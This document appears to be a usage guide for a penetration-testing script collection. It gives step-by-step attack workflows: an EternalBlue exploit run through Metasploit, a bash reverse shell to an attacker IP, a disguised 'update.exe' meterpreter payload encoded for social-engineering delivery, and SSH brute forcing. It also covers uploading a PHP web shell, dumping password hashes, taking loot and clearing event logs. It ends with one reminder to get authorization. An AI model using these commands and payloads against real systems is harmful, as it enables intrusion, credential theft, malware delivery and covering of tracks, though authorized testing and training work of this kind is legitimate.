# Practical Examples

This document provides real-world examples of how to use the template scripts for common penetration testing scenarios.

## Example 1: Basic Network Reconnaissance

**Scenario:** You need to scan a target network and identify open ports.

### Step 1: Configure Your Environment

```bash
cd scripts/config-templates
./quick_config.sh
```

Input:
- Target IP Address: `192.168.1.100`
- Target Network: `192.168.1.0/24`
- Your IP (LHOST): `10.10.14.5`
- Listener Port: `4444`
- Interface: `tun0`
- Output Directory: `/tmp/pentest-acme`

### Step 2: Ping Sweep

```bash
cd ../network
cp ping_sweep_template.sh my_ping_sweep.sh
```

Edit `my_ping_sweep.sh`:
```bash
NETWORK="192.168.1"
START_IP="1"
END_IP="254"
OUTPUT_FILE="/tmp/pentest-acme/active_hosts.txt"
```

Run:
```bash
./my_ping_sweep.sh
```

### Step 3: Port Scan Active Hosts

```bash
cp nmap_scan_template.sh my_nmap_scan.sh
```

Edit `my_nmap_scan.sh`:
```bash
TARGET="192.168.1.100"
PORT_RANGE="1-65535"
SCAN_TYPE="-sS -sV"
OUTPUT_FILE="/tmp/pentest-acme/nmap_scan.txt"
TIMING="4"
```

Run:
```bash
sudo ./my_nmap_scan.sh
```

### Results

You now have:
- List of active hosts: `/tmp/pentest-acme/active_hosts.txt`
- Detailed port scan: `/tmp/pentest-acme/nmap_scan.txt`

---

## Example 2: Exploiting SMB Vulnerability

**Scenario:** Target has SMB port open (445), you want to test for EternalBlue vulnerability.

### Step 1: Copy and Configure Template

```bash
cd scripts/metasploit
cp smb_exploit_template.rc my_eternalblue.rc
```

Edit `my_eternalblue.rc`:
```bash
# Replace placeholders:
{{RHOST}} → 192.168.1.100
{{RPORT}} → 445
{{LHOST}} → 10.10.14.5
{{LPORT}} → 4444
{{TARGET}} → 0
```

Using sed:
```bash
sed -i 's/{{RHOST}}/192.168.1.100/g' my_eternalblue.rc
sed -i 's/{{RPORT}}/445/g' my_eternalblue.rc
sed -i 's/{{LHOST}}/10.10.14.5/g' my_eternalblue.rc
sed -i 's/{{LPORT}}/4444/g' my_eternalblue.rc
sed -i 's/{{TARGET}}/0/g' my_eternalblue.rc
```

### Step 2: Run Exploit

```bash
msfconsole -r my_eternalblue.rc
```

### Step 3: Interact with Session

Once you get a session:
```
sessions -l                  # List sessions
sessions -i 1                # Interact with session 1
getuid                       # Check user
sysinfo                      # Get system info
```

---

## Example 3: Setting Up Reverse Shell Listener

**Scenario:** You need to catch a reverse shell from a compromised web application.

### Step 1: Generate Reverse Shell Payload

```bash
cd scripts/exploitation
cp reverse_shell_template.sh generate_shell.sh
```

Edit `generate_shell.sh`:
```bash
LHOST="10.10.14.5"
LPORT="4444"
SHELL_TYPE="bash"
```

Run:
```bash
./generate_shell.sh
```

This gives you:
```bash
bash -i >& /dev/tcp/10.10.14.5/4444 0>&1
```

### Step 2: Set Up Listener

```bash
cd scripts/network
cp netcat_listener_template.sh my_listener.sh
```

Edit `my_listener.sh`:
```bash
LPORT="4444"
MODE="listen"
OUTPUT_FILE="/tmp/pentest-acme/shell_output.txt"
```

Run:
```bash
./my_listener.sh
```

### Step 3: Execute Payload on Target

Inject the bash reverse shell command into the vulnerable web application, then interact with your shell through netcat.

---

## Example 4: Web Application Testing

**Scenario:** Testing a web application for SQL injection vulnerabilities.

### Step 1: Configure SQL Injection Script

```bash
cd scripts/exploitation
cp sql_injection_template.py my_sqli_test.py
```

Edit `my_sqli_test.py`:
```python
TARGET_URL = "http://192.168.1.100/login.php"
PARAMETER = "username"
METHOD = "POST"
COOKIE = ""  # Leave empty if no cookie needed
```

### Step 2: Run SQL Injection Test

```bash
python3 my_sqli_test.py
```

### Step 3: Analyze Results

Check the output for:
- Error messages indicating SQL injection
- Different response lengths
- SQL-related keywords in responses

---

## Example 5: Generating Windows Meterpreter Payload

**Scenario:** You need to create a Windows executable payload for social engineering.

### Step 1: Configure MSFVenom Template

```bash
cd scripts/payloads
cp msfvenom_template.sh generate_payload.sh
```

Edit `generate_payload.sh`:
```bash
LHOST="10.10.14.5"
LPORT="4444"
PAYLOAD_TYPE="windows"
FORMAT="exe"
OUTPUT_FILE="/tmp/pentest-acme/update.exe"
ENCODER="x86/shikata_ga_nai"
ITERATIONS="5"
```

### Step 2: Generate Payload

```bash
./generate_payload.sh
```

### Step 3: Set Up Handler

```bash
cd ../metasploit
cp reverse_shell_template.rc handler.rc
```

Edit `handler.rc`:
```bash
{{PAYLOAD}} → windows/meterpreter/reverse_tcp
{{LHOST}} → 10.10.14.5
{{LPORT}} → 4444
```

Replace placeholders:
```bash
sed -i 's/{{PAYLOAD}}/windows\/meterpreter\/reverse_tcp/g' handler.rc
sed -i 's/{{LHOST}}/10.10.14.5/g' handler.rc
sed -i 's/{{LPORT}}/4444/g' handler.rc
```

Run handler:
```bash
msfconsole -r handler.rc
```

### Step 4: Deliver and Execute

Once the target executes `update.exe`, you'll receive a meterpreter session.

---

## Example 6: SSH Brute Force Attack

**Scenario:** You have a target with SSH exposed and want to test for weak credentials.

### Step 1: Prepare Wordlists

```bash
# Create a small username list
echo -e "admin\nroot\nuser\ntomcat" > /tmp/users.txt

# Use a password list
# Download rockyou.txt or use a custom list
```

### Step 2: Configure Metasploit Script

```bash
cd scripts/metasploit
cp ssh_bruteforce_template.rc my_ssh_bruteforce.rc
```

Edit `my_ssh_bruteforce.rc`:
```bash
{{RHOSTS}} → 192.168.1.100
{{RPORT}} → 22
{{USER_FILE}} → /tmp/users.txt
{{PASS_FILE}} → /usr/share/wordlists/metasploit/common_passwords.txt
{{THREADS}} → 10
```

Replace placeholders:
```bash
sed -i 's/{{RHOSTS}}/192.168.1.100/g' my_ssh_bruteforce.rc
sed -i 's/{{RPORT}}/22/g' my_ssh_bruteforce.rc
sed -i 's/{{USER_FILE}}/\/tmp\/users.txt/g' my_ssh_bruteforce.rc
sed -i 's/{{PASS_FILE}}/\/usr\/share\/wordlists\/metasploit\/common_passwords.txt/g' my_ssh_bruteforce.rc
sed -i 's/{{THREADS}}/10/g' my_ssh_bruteforce.rc
```

Comment out the single credential lines:
```bash
# set USERNAME {{USERNAME}}
# set PASSWORD {{PASSWORD}}
```

Uncomment the wordlist lines:
```bash
set USER_FILE /tmp/users.txt
set PASS_FILE /usr/share/wordlists/metasploit/common_passwords.txt
```

### Step 3: Run Attack

```bash
msfconsole -r my_ssh_bruteforce.rc
```

Successful credentials will create sessions that you can interact with.

---

## Example 7: Deploying a PHP Web Shell

**Scenario:** You have file upload access to a web server and want to deploy a web shell.

### Step 1: Configure Web Shell

```bash
cd scripts/payloads
cp web_shell_template.php shell.php
```

Edit `shell.php`:
```php
$password = "MySecretPass123";  // Set a strong password
```

Replace placeholder:
```bash
sed -i 's/{{PASSWORD}}/MySecretPass123/g' shell.php
```

### Step 2: Upload Shell

Upload `shell.php` to the target web server through the vulnerable upload functionality.

### Step 3: Access Web Shell

Navigate to the uploaded shell:
```
http://192.168.1.100/uploads/shell.php?pass=MySecretPass123&cmd=whoami
```

Or use the web interface:
```
http://192.168.1.100/uploads/shell.php
```

Enter password: `MySecretPass123`

Execute commands through the web interface.

---

## Example 8: Complete Engagement Workflow

**Scenario:** Full penetration testing engagement workflow.

### Phase 1: Reconnaissance

```bash
# 1. Create engagement directory
mkdir -p /tmp/pentest-acme-corp
cd /tmp/pentest-acme-corp

# 2. Generate config
cd ~/scripts/config-templates
./quick_config.sh
# Enter: Target: 10.0.0.0/24, LHOST: 192.168.45.5, etc.

# 3. Source config
source /tmp/pentest-acme-corp/config.conf

# 4. Host discovery
cd ~/scripts/network
./ping_sweep_template.sh  # After customizing
```

### Phase 2: Scanning

```bash
# 1. Quick port scan
./masscan_template.sh  # Fast scan of all hosts

# 2. Detailed service scan
./nmap_scan_template.sh  # Service version detection
```

### Phase 3: Exploitation

```bash
# 1. Test for vulnerabilities
cd ~/scripts/exploitation
python3 sql_injection_template.py  # Test web apps

# 2. Exploit vulnerable services
cd ~/scripts/metasploit
msfconsole -r smb_exploit_template.rc
```

### Phase 4: Post-Exploitation

```bash
# From meterpreter session:
getuid
sysinfo
hashdump
download sensitive.txt /tmp/pentest-acme-corp/loot/
```

### Phase 5: Cleanup

```bash
# Clear tracks (only if authorized)
clearev  # From meterpreter

# Secure your loot
chmod 700 /tmp/pentest-acme-corp/loot
```

---

## Tips for Using Templates

### 1. Create an Engagement Script

```bash
#!/bin/bash
# engagement.sh - Master script for engagement

source ./config.conf

echo "[+] Starting engagement against $TARGET_NETWORK"
echo "[+] LHOST: $LHOST:$LPORT_MAIN"

# Run each phase
./recon.sh
./scan.sh
./exploit.sh
```

### 2. Use Environment Variables

Instead of sed replacements, modify scripts to use environment variables:

```bash
# Original:
TARGET="{{TARGET_IP}}"

# Modified:
TARGET="${TARGET_IP:-192.168.1.100}"  # Default if not set
```

### 3. Create Aliases

```bash
# Add to ~/.bashrc
alias pentest-listener='nc -lvnp 4444'
alias pentest-webserver='python3 -m http.server 8000'
alias pentest-smbserver='impacket-smbserver share . -smb2support'
```

### 4. Script Chaining

```bash
# Chain multiple operations
./nmap_scan.sh && ./parse_results.sh && ./exploit.sh
```

---

**Remember:** Always ensure you have proper authorization before testing any systems!
